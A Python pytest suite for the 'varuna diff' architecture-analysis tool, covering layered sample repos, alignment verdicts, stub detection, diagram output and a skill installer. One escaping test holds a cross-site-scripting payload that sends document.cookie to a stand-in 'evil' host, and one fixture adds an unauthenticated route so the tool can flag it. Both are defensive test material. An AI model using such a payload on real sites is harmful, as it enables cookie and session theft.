"""Comprehensive V2 unit and integration tests for `varuna diff`, fixed containers, AST semantics, precedent mining, views, visual emitters, diagram compilation, and skill installer."""

from __future__ import annotations

import subprocess
from pathlib import Path

import pytest
from PIL import Image
from typer.testing import CliRunner

import varuna.enrichment.llm_agent as llm_agent
from varuna.cli import app, run_diff
from varuna.diff.skill_installer import (
    SkillAgentTarget,
    SkillInstallScope,
    install_varuna_skill,
)
from varuna.emitters.visual_layout import build_c3_diff_scene, build_c4_blast_radius_scene
from varuna.models.diff_schema import (
    AlignmentVerdict,
    ChangeClassification,
    ChangeStatus,
    EdgeSemantics,
    FitnessGateStatus,
    GoalSource,
    GoalVerdict,
    ViewLens,
)

REPO_ROOT = Path(__file__).resolve().parent.parent


def _git(cwd: Path, *args: str) -> None:
    subprocess.run(
        # Isolate fixtures from the developer's global config (e.g. commit.gpgsign=true).
        ["git", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", *args],
        cwd=cwd,
        check=True,
        capture_output=True,
        text=True,
    )


def _init_sample_architecture_repo(repo_dir: Path, include_policy: bool = True) -> None:
    """Create a realistic multi-container layered Python repository with Git baseline `main`."""
    repo_dir.mkdir(parents=True, exist_ok=True)
    _git(repo_dir, "init", "-b", "main")
    _git(repo_dir, "config", "user.email", "architect@example.com")
    _git(repo_dir, "config", "user.name", "Varuna Test")

    (repo_dir / "pyproject.toml").write_text(
        '[project]\nname = "commerce-core"\ndependencies = ["psycopg>=3.1", "stripe>=9.0"]\n',
        encoding="utf-8",
    )
    if include_policy:
        (repo_dir / ".varuna.yaml").write_text(
            """version: 1
layers:
  - name: api
    namespaces: [api]
  - name: services
    namespaces: [billing, orders]
  - name: foundation
    namespaces: [models]
forbid_dependencies:
  - from: models
    to: "*"
    severity: CRITICAL
    reason: "Domain models must stay dependency-free sinks."
""",
            encoding="utf-8",
        )

    # Foundation layer: models/schemas.py (imported across >=3 namespaces -> utility sink)
    models_dir = repo_dir / "src" / "commerce" / "models"
    models_dir.mkdir(parents=True)
    (models_dir / "schemas.py").write_text(
        '''"""Shared commerce domain schemas."""

class OrderRecord:
    def __init__(self, order_id: str, cents: int) -> None:
        self.order_id = order_id
        self.cents = cents

class InvoiceRecord:
    def __init__(self, invoice_id: str, order_id: str) -> None:
        self.invoice_id = invoice_id
        self.order_id = order_id
''',
        encoding="utf-8",
    )

    # Orders domain
    orders_dir = repo_dir / "src" / "commerce" / "orders"
    orders_dir.mkdir(parents=True)
    (orders_dir / "order_repo.py").write_text(
        '''"""Order persistence repository."""
import psycopg
from commerce.models.schemas import OrderRecord

class OrderRepository:
    def fetch_order(self, order_id: str) -> OrderRecord:
        return OrderRecord(order_id, 5000)
''',
        encoding="utf-8",
    )
    (orders_dir / "order_service.py").write_text(
        '''"""Order orchestration service."""
from commerce.models.schemas import OrderRecord
from commerce.orders.order_repo import OrderRepository

class OrderService:
    def load_order(self, order_id: str) -> OrderRecord:
        return OrderRepository().fetch_order(order_id)
''',
        encoding="utf-8",
    )

    # Billing domain
    billing_dir = repo_dir / "src" / "commerce" / "billing"
    billing_dir.mkdir(parents=True)
    (billing_dir / "stripe_gateway.py").write_text(
        '''"""Stripe payment adapter."""
import stripe
from commerce.models.schemas import OrderRecord

class StripeGateway:
    def charge_card(self, order: OrderRecord) -> str:
        return f"ch_{order.order_id}"
''',
        encoding="utf-8",
    )
    (billing_dir / "invoice_service.py").write_text(
        '''"""Billing invoice processor."""
from commerce.models.schemas import InvoiceRecord, OrderRecord
from commerce.billing.stripe_gateway import StripeGateway

class InvoiceService:
    def create_invoice(self, order: OrderRecord) -> InvoiceRecord:
        charge_id = StripeGateway().charge_card(order)
        return InvoiceRecord(charge_id, order.order_id)
''',
        encoding="utf-8",
    )

    # API entrypoint layer with consistent @require_auth guard across peer routes
    api_dir = repo_dir / "src" / "commerce" / "api"
    api_dir.mkdir(parents=True)
    (api_dir / "checkout_routes.py").write_text(
        '''"""HTTP checkout API controller."""
from commerce.models.schemas import InvoiceRecord
from commerce.orders.order_service import OrderService
from commerce.billing.invoice_service import InvoiceService

def require_auth(fn):
    return fn

class Router:
    def post(self, path: str):
        def dec(fn):
            return fn
        return dec

    def get(self, path: str):
        def dec(fn):
            return fn
        return dec

router = Router()

@router.post("/checkout")
@require_auth
def checkout_endpoint(order_id: str) -> InvoiceRecord:
    order = OrderService().load_order(order_id)
    return InvoiceService().create_invoice(order)

@router.get("/orders/{order_id}")
@require_auth
def get_order_endpoint(order_id: str):
    return OrderService().load_order(order_id)
''',
        encoding="utf-8",
    )

    _git(repo_dir, "add", ".")
    _git(repo_dir, "commit", "-m", "Initial clean layered commerce architecture")


def test_clean_aligned_changeset_determinism_views_and_visual_artifacts(tmp_path: Path) -> None:
    """Verify a well-architected feature scores ALIGNED/PASS, emits Matrix & Temporal Flow PNG/SVG/HTML/MD, and is byte-identical across runs."""
    repo_dir = tmp_path / "commerce_repo"
    _init_sample_architecture_repo(repo_dir, include_policy=True)

    _git(repo_dir, "checkout", "-b", "feat/refunds")

    # 1. Extend foundation schema cleanly (stays zero-dependency leaf sink)
    schemas_py = repo_dir / "src" / "commerce" / "models" / "schemas.py"
    schemas_py.write_text(
        schemas_py.read_text(encoding="utf-8")
        + "\nclass RefundReceipt:\n    def __init__(self, refund_id: str) -> None:\n        self.refund_id = refund_id\n",
        encoding="utf-8",
    )

    # 2. Add RefundService inside billing calling StripeGateway
    (repo_dir / "src" / "commerce" / "billing" / "refund_service.py").write_text(
        '''"""Refund workflow service."""
from commerce.models.schemas import OrderRecord, RefundReceipt
from commerce.billing.stripe_gateway import StripeGateway

class RefundService:
    def issue_refund(self, order: OrderRecord) -> RefundReceipt:
        tx = StripeGateway().charge_card(order)
        return RefundReceipt(f"re_{tx}")
''',
        encoding="utf-8",
    )

    # 3. Wire new POST /refunds route WITH @require_auth guard matching peer routes
    routes_py = repo_dir / "src" / "commerce" / "api" / "checkout_routes.py"
    routes_py.write_text(
        routes_py.read_text(encoding="utf-8")
        + """
from commerce.billing.refund_service import RefundService
from commerce.models.schemas import RefundReceipt

@router.post("/refunds")
@require_auth
def refund_endpoint(order_id: str) -> RefundReceipt:
    order = OrderService().load_order(order_id)
    return RefundService().issue_refund(order)
""",
        encoding="utf-8",
    )

    # 4. Add reaching test file
    tests_dir = repo_dir / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_refunds.py").write_text(
        "from commerce.billing.refund_service import RefundService\n"
        "def test_refund_ok(): assert RefundService is not None\n",
        encoding="utf-8",
    )

    _git(repo_dir, "add", ".")
    _git(
        repo_dir,
        "commit",
        "-m",
        "Add RefundService, RefundReceipt schema, and POST /refunds endpoint",
    )

    out_1 = tmp_path / "out_run1"
    out_2 = tmp_path / "out_run2"

    res1, arts1 = run_diff(
        repo_path=repo_dir,
        output_dir=out_1,
        ref_spec="main...feat/refunds",
        view=ViewLens.ALL,
    )
    _res2, arts2 = run_diff(
        repo_path=repo_dir,
        output_dir=out_2,
        ref_spec="main...feat/refunds",
        view=ViewLens.ALL,
    )

    # Verify Alignment Verdict, Fitness Gate & Score
    assert res1.alignment.verdict == AlignmentVerdict.ALIGNED
    assert res1.alignment.fitness_gate == FitnessGateStatus.PASS
    assert res1.alignment.score >= 95.0
    assert res1.alignment.policy_loaded is True
    assert not res1.alignment.precedent_violations
    assert not res1.alignment.new_c3_cycles
    assert not res1.alignment.new_c4_cycles

    # Verify Commit-Message Goal Discovery & Behavioral Slices
    assert res1.goal_evaluation.goal_source == GoalSource.COMMIT_MESSAGES
    assert res1.goal_evaluation.verdict == GoalVerdict.ACHIEVED
    assert not res1.goal_evaluation.unwired_modules
    assert not res1.goal_evaluation.hollow_stubs_detected
    assert len(res1.goal_evaluation.behavioral_slices) >= 1
    assert "tests/test_refunds.py" in res1.goal_evaluation.test_files_touched

    # Verify 0-hop vs 1-hop blast-radius scoping
    assert "src.commerce.billing.refund_service" in res1.blast_radius_0hop
    assert "src.commerce.models.schemas" in res1.blast_radius_0hop
    assert "src.commerce.api.checkout_routes" in res1.blast_radius_0hop
    assert "src.commerce.billing.stripe_gateway" in res1.blast_radius_1hop
    assert len(res1.blast_radius_1hop) > len(res1.blast_radius_0hop)

    # Verify Surface/Layer Matrix & Temporal Sequence Flow Views
    assert len(res1.surface_matrix.layer_order) >= 3
    assert len(res1.surface_matrix.surface_changes) >= 1
    assert len(res1.surface_matrix.hotspots) == 3
    assert len(res1.temporal_flow.traces) >= 1
    assert len(res1.temporal_flow.caller_watchlist) >= 1

    # Verify all 12 Visual & Structured Artifacts exist and are non-trivial
    expected_keys = (
        "matrix_png",
        "matrix_svg",
        "flow_png",
        "flow_svg",
        "c3_png",
        "c3_svg",
        "c4_png",
        "c4_svg",
        "html",
        "likec4",
        "markdown",
        "json",
    )
    for key in expected_keys:
        assert arts1[key].is_file(), f"Missing artifact {key}"
        assert arts1[key].stat().st_size > 200

    for png_key in ("matrix_png", "flow_png", "c3_png", "c4_png"):
        with Image.open(arts1[png_key]) as img:
            assert img.width >= 1600
            assert img.height >= 700

    html_content = arts1["html"].read_text(encoding="utf-8")
    assert "Surface / Layer Matrix" in html_content
    assert "Temporal Sequence Flow" in html_content
    assert "RefundService" in html_content

    md_content = arts1["markdown"].read_text(encoding="utf-8")
    assert "sequenceDiagram" in md_content
    assert "RefundService" in md_content

    # Strict Determinism Guarantee: Two identical runs emit byte-identical outputs!
    for det_key in ("json", "matrix_svg", "flow_svg", "c3_svg", "c4_svg", "html", "markdown"):
        assert arts1[det_key].read_text(encoding="utf-8") == arts2[det_key].read_text(
            encoding="utf-8"
        ), f"Non-deterministic output in {det_key}"

    # Verify CLI `--view matrix` and `--view flow` flags
    runner = CliRunner()
    res_matrix = runner.invoke(
        app,
        [
            "diff",
            str(repo_dir),
            "main...feat/refunds",
            "-o",
            str(tmp_path / "cli_matrix"),
            "--view",
            "matrix",
        ],
    )
    assert res_matrix.exit_code == 0
    md_matrix = (tmp_path / "cli_matrix" / "varuna-diff.md").read_text(encoding="utf-8")
    assert "Surface" in md_matrix and "Matrix" in md_matrix

    res_flow = runner.invoke(
        app,
        [
            "diff",
            str(repo_dir),
            "main...feat/refunds",
            "-o",
            str(tmp_path / "cli_flow"),
            "-V",
            "flow",
        ],
    )
    assert res_flow.exit_code == 0
    md_flow = (tmp_path / "cli_flow" / "varuna-diff.md").read_text(encoding="utf-8")
    assert "sequenceDiagram" in md_flow


def test_fixed_structural_containers_never_vanish_or_merge_on_bad_imports(
    tmp_path: Path,
) -> None:
    """Verify introducing a cross-domain upward import (`models/schemas -> api/checkout_routes`) keeps `comp_models` intact while flagging CRITICAL_VIOLATION."""
    repo_dir = tmp_path / "deviated_repo"
    _init_sample_architecture_repo(repo_dir, include_policy=True)

    # 1. Contaminate leaf sink `models/schemas.py` by importing upward from `api/checkout_routes.py`
    schemas_py = repo_dir / "src" / "commerce" / "models" / "schemas.py"
    schemas_py.write_text(
        "from commerce.api.checkout_routes import checkout_endpoint\n"
        + schemas_py.read_text(encoding="utf-8")
        + "\ndef bad_sink_helper():\n    return checkout_endpoint('123')\n",
        encoding="utf-8",
    )

    # 2. Add an untracked, unwired module with zero callers and no route/CLI decorators
    (repo_dir / "src" / "commerce" / "billing" / "orphan_calc.py").write_text(
        '''"""Forgotten unwired calculator."""
def compute_tax(amount: int) -> int:
    return int(amount * 0.1)
''',
        encoding="utf-8",
    )

    out_dir = tmp_path / "deviated_out"
    diff_res, arts = run_diff(repo_path=repo_dir, output_dir=out_dir)

    # Fixed Structural Containers: `comp_models`, `comp_api`, `comp_orders`, and `comp_billing` MUST all remain distinct active containers!
    comp_map = {cd.id: cd for cd in diff_res.component_diffs}
    for expected_cid in ("comp_models", "comp_api", "comp_orders", "comp_billing"):
        assert expected_cid in comp_map
        assert comp_map[expected_cid].is_structural_container is True
        assert comp_map[expected_cid].status != ChangeStatus.REMOVED
    assert "src.commerce.models.schemas" in comp_map["comp_models"].modules_after

    # Working tree uncommitted diff with no --goal reports NO_GOAL_SPECIFIED
    assert diff_res.changeset.is_working_tree is True
    assert diff_res.goal_evaluation.verdict == GoalVerdict.NO_GOAL_SPECIFIED
    assert "src.commerce.billing.orphan_calc" in diff_res.goal_evaluation.unwired_modules
    assert diff_res.module_diffs["src.commerce.billing.orphan_calc"].status == ChangeStatus.ADDED

    # Verdict must be DEVIATED + CRITICAL_VIOLATION fitness gate
    assert diff_res.alignment.verdict == AlignmentVerdict.DEVIATED
    assert diff_res.alignment.fitness_gate == FitnessGateStatus.CRITICAL_VIOLATION
    assert diff_res.alignment.score < 65.0
    rule_ids = {item.rule_id for item in diff_res.alignment.ledger}
    assert "UNWIRED_NEW_MODULE" in rule_ids
    assert ("POLICY_LAYER_VIOLATION" in rule_ids) or ("SINK_CONTAMINATION" in rule_ids)
    assert len(diff_res.alignment.new_c3_cycles) >= 1 or len(diff_res.alignment.new_c4_cycles) >= 1

    # Surface/Layer Matrix must mark the upward `models -> api` dependency as `is_upward_violation=True`
    assert any(cell.is_upward_violation for cell in diff_res.surface_matrix.matrix_cells)

    # Visual scenes and SVGs must contain crimson `#DC2626` violation highlights
    c3_scene = build_c3_diff_scene(diff_res)
    c4_scene = build_c4_blast_radius_scene(diff_res, hop_level=1)
    assert any(e.is_violation and e.color == "#DC2626" for e in c3_scene.edges)
    assert any(e.is_violation and e.color == "#DC2626" for e in c4_scene.edges)
    assert "#DC2626" in arts["matrix_svg"].read_text(encoding="utf-8")
    assert "#DC2626" in arts["c4_svg"].read_text(encoding="utf-8")

    # Temporal Flow remediation playbook must explain how to fix the violations
    assert len(diff_res.temporal_flow.remediation_playbook) >= 2

    # Verify CLI `--fail-on deviated` exits with code 2, whereas `--fail-on none` exits with code 0
    runner = CliRunner()
    ok_res = runner.invoke(
        app, ["diff", str(repo_dir), "-o", str(tmp_path / "cli_ok"), "--fail-on", "none"]
    )
    assert ok_res.exit_code == 0

    gate_res = runner.invoke(
        app,
        [
            "diff",
            str(repo_dir),
            "-o",
            str(tmp_path / "cli_gate"),
            "--fail-on",
            "deviated",
            "--goal",
            "Implement tax calculation endpoint",
        ],
    )
    assert gate_res.exit_code == 2


def test_mechanical_collapsing_and_contract_mutation_taint_propagation(tmp_path: Path) -> None:
    """Verify comment/docstring/TYPE_CHECKING-only edits collapse as MECHANICAL, while mutating OrderRecord fields classifies CONTRACT_MUTATING and taints OrderRecord callers."""
    repo_dir = tmp_path / "semantics_repo"
    _init_sample_architecture_repo(repo_dir, include_policy=True)

    # 1. Purely mechanical edit on `billing/stripe_gateway.py`: comments, docstring tweak, and `if TYPE_CHECKING:` import!
    gateway_py = repo_dir / "src" / "commerce" / "billing" / "stripe_gateway.py"
    gateway_py.write_text(
        '''"""Stripe payment adapter with expanded module documentation."""
from typing import TYPE_CHECKING
import stripe
from commerce.models.schemas import OrderRecord

if TYPE_CHECKING:
    from commerce.api.checkout_routes import Router

# Formatting and type-checking-only annotation update
class StripeGateway:
    def charge_card(self, order: OrderRecord) -> str:
        return f"ch_{order.order_id}"
''',
        encoding="utf-8",
    )

    # 2. Contract-mutating field addition on `OrderRecord` (leaving `InvoiceRecord` untouched!)
    schemas_py = repo_dir / "src" / "commerce" / "models" / "schemas.py"
    schemas_py.write_text(
        '''"""Shared commerce domain schemas."""

class OrderRecord:
    def __init__(self, order_id: str, cents: int, currency: str = "USD") -> None:
        self.order_id = order_id
        self.cents = cents
        self.currency = currency

class InvoiceRecord:
    def __init__(self, invoice_id: str, order_id: str) -> None:
        self.invoice_id = invoice_id
        self.order_id = order_id
''',
        encoding="utf-8",
    )

    diff_res, _ = run_diff(repo_path=repo_dir)

    gw_id = "src.commerce.billing.stripe_gateway"
    schemas_id = "src.commerce.models.schemas"

    # Verify `stripe_gateway.py` is MECHANICAL, collapsed out of 0-hop, and `TYPE_CHECKING` created zero cycles!
    gw_md = diff_res.module_diffs[gw_id]
    assert gw_md.change_classification == ChangeClassification.MECHANICAL
    assert gw_id in diff_res.collapsed_mechanical_modules
    assert gw_id not in diff_res.blast_radius_0hop
    assert not diff_res.alignment.new_c3_cycles
    assert not diff_res.alignment.new_c4_cycles

    comp_billing = next(c for c in diff_res.component_diffs if c.id == "comp_billing")
    assert comp_billing.mechanical_hidden_count >= 1

    # Verify `schemas.py` is CONTRACT_MUTATING on `OrderRecord` (and NOT `InvoiceRecord`)
    schemas_md = diff_res.module_diffs[schemas_id]
    assert schemas_md.change_classification == ChangeClassification.CONTRACT_MUTATING
    assert any("OrderRecord" in c for c in schemas_md.mutated_contracts)
    assert not any("InvoiceRecord" in c for c in schemas_md.mutated_contracts)

    # Callers importing `OrderRecord` (e.g., `order_repo`, `order_service`, `invoice_service`, `stripe_gateway`) are tainted with DATA_CONTRACT,
    # whereas `checkout_routes` (which imports ONLY `InvoiceRecord` from `schemas`) is NOT tainted by `OrderRecord`!
    tainted_sources = {
        ed.source
        for ed in diff_res.edge_diffs
        if ed.target == schemas_id
        and ed.semantics == EdgeSemantics.DATA_CONTRACT
        and any("OrderRecord" in tc for tc in ed.tainted_contracts)
    }
    assert "src.commerce.orders.order_repo" in tainted_sources
    assert "src.commerce.orders.order_service" in tainted_sources
    assert "src.commerce.api.checkout_routes" not in tainted_sources


def test_zero_config_statistical_precedent_and_peer_decorator_outlier_mining(
    tmp_path: Path,
) -> None:
    """Verify ZERO_PRECEDENT_EDGE (api -> order_repo shortcut) and PEER_DECORATOR_OUTLIER (missing @require_auth) trigger with NO `.varuna.yaml`!"""
    repo_dir = tmp_path / "zero_config_repo"
    _init_sample_architecture_repo(repo_dir, include_policy=False)
    assert not (repo_dir / ".varuna.yaml").exists()

    # In baseline `checkout_routes.py`:
    # - `api` has >=2 edges to `orders.order_service` (`IMPORTS` + `CALLS` on `OrderService`) and 0 edges to `orders.order_repo`.
    # - Both baseline routes (`POST /checkout` and `GET /orders/{order_id}`) carry `@require_auth` (100% peer prevalence).
    # Now add a new route in `api` that (a) bypasses `order_service` to call `OrderRepository` directly AND (b) omits `@require_auth`!
    routes_py = repo_dir / "src" / "commerce" / "api" / "checkout_routes.py"
    routes_py.write_text(
        routes_py.read_text(encoding="utf-8")
        + """
from commerce.orders.order_repo import OrderRepository

@router.post("/orders/raw-dump")
def unauthenticated_repo_shortcut(order_id: str):
    return OrderRepository().fetch_order(order_id)
""",
        encoding="utf-8",
    )

    diff_res, _ = run_diff(repo_path=repo_dir)

    assert diff_res.alignment.policy_loaded is False
    outlier_kinds = {pv.outlier_kind for pv in diff_res.alignment.precedent_violations}
    assert "ZERO_PRECEDENT_EDGE" in outlier_kinds
    assert "PEER_DECORATOR_OUTLIER" in outlier_kinds
    assert diff_res.alignment.fitness_gate != FitnessGateStatus.PASS

    ledger_rules = {item.rule_id for item in diff_res.alignment.ledger}
    assert "ZERO_PRECEDENT_EDGE" in ledger_rules
    assert "PEER_DECORATOR_OUTLIER" in ledger_rules


def test_hollow_stub_goal_rejection_and_real_implementation_achievement(tmp_path: Path) -> None:
    """Verify an added function with `raise NotImplementedError` / `pass` is flagged in `hollow_stubs_detected` and CANNOT achieve `GoalVerdict.ACHIEVED`."""
    repo_dir = tmp_path / "stub_goal_repo"
    _init_sample_architecture_repo(repo_dir, include_policy=True)

    cancel_py = repo_dir / "src" / "commerce" / "orders" / "cancellation_service.py"
    cancel_py.write_text(
        '''"""Order cancellation workflow (hollow stub)."""
class CancellationService:
    def cancel_order(self, order_id: str) -> None:
        raise NotImplementedError("TODO: wire cancellation")
''',
        encoding="utf-8",
    )
    routes_py = repo_dir / "src" / "commerce" / "api" / "checkout_routes.py"
    base_routes_src = routes_py.read_text(encoding="utf-8")
    routes_py.write_text(
        base_routes_src
        + """
from commerce.orders.cancellation_service import CancellationService

@router.post("/orders/cancel")
@require_auth
def cancel_endpoint(order_id: str):
    return CancellationService().cancel_order(order_id)
""",
        encoding="utf-8",
    )
    _git(repo_dir, "add", ".")
    _git(repo_dir, "commit", "-m", "wip")

    sha_stub = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=repo_dir,
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()

    # Noise commit ("wip") without --goal -> NO_GOAL_SPECIFIED
    res_no_goal, _ = run_diff(repo_path=repo_dir, commit=sha_stub)
    assert res_no_goal.goal_evaluation.verdict == GoalVerdict.NO_GOAL_SPECIFIED
    assert len(res_no_goal.goal_evaluation.hollow_stubs_detected) >= 1

    # With explicit --goal, hollow stub MUST be caught and capped at PARTIALLY_ACHIEVED (never ACHIEVED!)
    goal_str = "Add CancellationService and POST /orders/cancel endpoint"
    res_stub, _ = run_diff(repo_path=repo_dir, commit=sha_stub, goal=goal_str)
    assert res_stub.goal_evaluation.goal_source == GoalSource.CLI_FLAG
    assert len(res_stub.goal_evaluation.hollow_stubs_detected) >= 1
    assert any("cancel_order" in stub for stub in res_stub.goal_evaluation.hollow_stubs_detected)
    assert any(s.is_hollow_stub for s in res_stub.goal_evaluation.behavioral_slices)
    assert res_stub.goal_evaluation.verdict != GoalVerdict.ACHIEVED
    assert res_stub.goal_evaluation.verdict == GoalVerdict.PARTIALLY_ACHIEVED

    # Replace hollow stub with real implementation -> now achieves GoalVerdict.ACHIEVED!
    cancel_py.write_text(
        '''"""Order cancellation workflow."""
from commerce.models.schemas import OrderRecord
from commerce.orders.order_repo import OrderRepository

class CancellationService:
    def cancel_order(self, order_id: str) -> OrderRecord:
        return OrderRepository().fetch_order(order_id)
''',
        encoding="utf-8",
    )
    diff_real, _ = run_diff(repo_path=repo_dir, base_ref="main", goal=goal_str)
    assert not diff_real.goal_evaluation.hollow_stubs_detected
    assert diff_real.goal_evaluation.verdict == GoalVerdict.ACHIEVED

    # A goal with no overlap with the change is MISSING / NOT_ACHIEVED, not PARTIAL just
    # because some module changed.
    diff_unrelated, _ = run_diff(
        repo_path=repo_dir, base_ref="main", goal="Add quantum teleportation telemetry dashboard"
    )
    ge = diff_unrelated.goal_evaluation
    assert [r.status for r in ge.requirements] == ["MISSING"]
    assert ge.verdict == GoalVerdict.NOT_ACHIEVED


def test_compile_diagram_cli_command_and_no_key_guard(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify `varuna compile-diagram` guards missing API keys cleanly and writes `.varuna.yaml` via VLM payload."""
    diagram_png = tmp_path / "target-arch.png"
    Image.new("RGB", (320, 200), color=(248, 250, 252)).save(diagram_png)
    out_yaml = tmp_path / "compiled.varuna.yaml"

    for env_var in ("GEMINI_API_KEY", "GOOGLE_API_KEY", "OPENAI_API_KEY", "ANTHROPIC_API_KEY"):
        monkeypatch.delenv(env_var, raising=False)

    runner = CliRunner()
    no_key_res = runner.invoke(
        app, ["compile-diagram", str(diagram_png), "--output", str(out_yaml)]
    )
    assert no_key_res.exit_code == 1
    assert "Diagram Compilation Error" in no_key_res.output

    # Mock VLM JSON response and verify end-to-end policy YAML emission + Rich summary
    monkeypatch.setenv("GEMINI_API_KEY", "test-mock-key")
    monkeypatch.setattr(
        llm_agent,
        "_dispatch_json_llm",
        lambda *_args, **_kwargs: {
            "version": 1,
            "layers": [
                {"name": "entrypoints", "namespaces": ["api"]},
                {"name": "domain", "namespaces": ["orders", "billing"]},
                {"name": "foundation", "namespaces": ["models"]},
            ],
            "forbid_dependencies": [
                {
                    "from": "models",
                    "to": "*",
                    "severity": "CRITICAL",
                    "reason": "Models are leaf contracts.",
                }
            ],
            "allowed_external_callers": {"stripe": ["billing"]},
        },
    )

    ok_res = runner.invoke(app, ["compile-diagram", str(diagram_png), "-o", str(out_yaml)])
    assert ok_res.exit_code == 0
    assert out_yaml.is_file()
    yaml_txt = out_yaml.read_text(encoding="utf-8")
    assert "entrypoints" in yaml_txt
    assert "forbid_dependencies" in yaml_txt
    assert "Extracted Architectural Layers" in ok_res.output


def test_portable_skill_installer_all_agents_and_scopes(tmp_path: Path) -> None:
    """Verify `install_varuna_skill` and CLI `install-skill` for Antigravity, Claude Code, and Codex."""
    ws = tmp_path / "ws"
    home = tmp_path / "home"
    ws.mkdir()
    home.mkdir()

    ws_files = install_varuna_skill(
        target=SkillAgentTarget.ALL,
        scope=SkillInstallScope.WORKSPACE,
        workspace_root=ws,
        home_dir=home,
    )
    assert (ws / ".agents" / "skills" / "varuna-diff" / "SKILL.md") in ws_files
    assert (ws / ".claude" / "skills" / "varuna-diff" / "SKILL.md") in ws_files
    assert (ws / ".agents" / "skills" / "varuna-diff" / "references" / "output-schema.md").is_file()

    global_files = install_varuna_skill(
        target=SkillAgentTarget.ALL,
        scope=SkillInstallScope.GLOBAL,
        workspace_root=ws,
        home_dir=home,
    )
    assert (home / ".gemini" / "config" / "skills" / "varuna-diff" / "SKILL.md") in global_files
    assert (home / ".claude" / "skills" / "varuna-diff" / "SKILL.md") in global_files
    assert (home / ".codex" / "skills" / "varuna-diff" / "SKILL.md") in global_files

    runner = CliRunner()
    custom_dest = tmp_path / "custom_skills"
    cli_res = runner.invoke(app, ["install-skill", "--dest", str(custom_dest)])
    assert cli_res.exit_code == 0
    assert (custom_dest / "varuna-diff" / "SKILL.md").is_file()


def test_dogfood_varuna_diff_on_project_varuna_itself(tmp_path: Path) -> None:
    """Dogfood `varuna diff` on `project-varuna` itself and verify ALIGNED verdict and PASS fitness gate."""
    out_dir = tmp_path / "self_diff"
    diff_res, arts = run_diff(
        repo_path=REPO_ROOT,
        output_dir=out_dir,
        goal="Upgrade Varuna diff to v2 with fixed boundaries, precedent mining, Surface Layer Matrix, and Temporal Sequence Flow",
    )
    assert diff_res.alignment.verdict == AlignmentVerdict.ALIGNED
    assert diff_res.alignment.fitness_gate == FitnessGateStatus.PASS
    assert diff_res.alignment.score >= 90.0
    assert not diff_res.alignment.new_c3_cycles
    assert not diff_res.alignment.new_c4_cycles
    for art_key in ("matrix_png", "flow_png", "c3_png", "c4_png", "html", "markdown", "json"):
        assert arts[art_key].is_file()


def test_zero_legacy_terminology_in_codebase_skills_and_docs() -> None:
    """Assert zero case-insensitive occurrences of legacy role/mode terms across `src/varuna/`, `skills/`, `.agents/`, `tests/`, and docs."""
    disallowed_terms = (
        "sen" + "ior",
        "jun" + "ior",
        "persona" + "mode",
    )
    roots_to_scan = [
        REPO_ROOT / "src" / "varuna",
        REPO_ROOT / "skills",
        REPO_ROOT / ".agents",
        REPO_ROOT / "tests",
    ]
    individual_files = [
        REPO_ROOT / "README.md",
        REPO_ROOT / "docs" / "plans" / "changeset-architectural-diff.md",
    ]

    candidate_files: list[Path] = []
    for root in roots_to_scan:
        if root.exists():
            candidate_files.extend(sorted(root.rglob("*.py")))
            candidate_files.extend(sorted(root.rglob("*.md")))
    for f in individual_files:
        if f.is_file():
            candidate_files.append(f)

    offenders: list[str] = []
    for path in candidate_files:
        lowered = path.read_text(encoding="utf-8").lower()
        for term in disallowed_terms:
            if term in lowered:
                rel = path.relative_to(REPO_ROOT).as_posix()
                offenders.append(f"{rel} contains '{term}'")

    assert not offenders, f"Disallowed legacy terms found: {offenders}"


def test_inline_handler_args_cannot_break_out_of_js_string():
    import html as html_mod
    import json

    from varuna.emitters.diff_html_emitter import _js_arg

    payload = "x');fetch('//evil?'+document.cookie);('.py"
    encoded = _js_arg(payload)
    # No raw quote may close the double-quoted attribute.
    assert '"' not in encoded
    # After the browser decodes the attribute, the JS sees one valid string literal.
    decoded = html_mod.unescape(encoded)
    assert json.loads(decoded) == payload


@pytest.mark.parametrize(
    ("verdict", "gate", "threshold", "expected"),
    [
        # A gate rule (e.g. a new module cycle) can force CRITICAL_VIOLATION while the score stays ALIGNED.
        ("ALIGNED", "CRITICAL_VIOLATION", "deviated", True),
        ("ALIGNED", "CRITICAL_VIOLATION", "drifting", True),
        ("ALIGNED", "NEW_DEVIATION", "deviated", False),
        ("ALIGNED", "NEW_DEVIATION", "drifting", True),
        ("DRIFTING", "NEW_DEVIATION", "deviated", False),
        ("DEVIATED", "CRITICAL_VIOLATION", "deviated", True),
        ("ALIGNED", "PASS", "drifting", False),
        ("DEVIATED", "CRITICAL_VIOLATION", "none", False),
    ],
)
def test_fail_on_threshold_respects_fitness_gate(verdict, gate, threshold, expected):
    from varuna.models.diff_schema import (
        AlignmentReport,
        AlignmentVerdict,
        FailOnThreshold,
        FitnessGateStatus,
    )

    report = AlignmentReport(
        verdict=AlignmentVerdict(verdict), fitness_gate=FitnessGateStatus(gate)
    )
    assert report.breaches(FailOnThreshold(threshold)) is expected


def test_explicit_base_diffs_from_merge_base_not_base_tip(tmp_path: Path):
    from varuna.diff.git_loader import resolve_changeset_refs

    repo = tmp_path / "repo"
    repo.mkdir()
    _git(repo, "init", "-b", "main")
    _git(repo, "config", "user.email", "architect@example.com")
    _git(repo, "config", "user.name", "Varuna Test")
    (repo / "core.py").write_text("X = 1\n", encoding="utf-8")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", "base")
    _git(repo, "checkout", "-b", "feature")
    (repo / "feature_mod.py").write_text("Y = 2\n", encoding="utf-8")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", "feature work")
    # main moves on after the branch was cut
    _git(repo, "checkout", "main")
    (repo / "main_only.py").write_text("Z = 3\n", encoding="utf-8")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", "unrelated main work")
    _git(repo, "checkout", "feature")

    for head in ("feature", None):  # explicit head ref, and live working tree
        cs = resolve_changeset_refs(repo, base_ref="main", head_ref=head)
        paths = {f.path for f in cs.files_changed}
        assert "feature_mod.py" in paths
        assert "main_only.py" not in paths, f"head={head}: main's later commit shown as reverted"
        assert [c.subject for c in cs.commits] == ["feature work"]
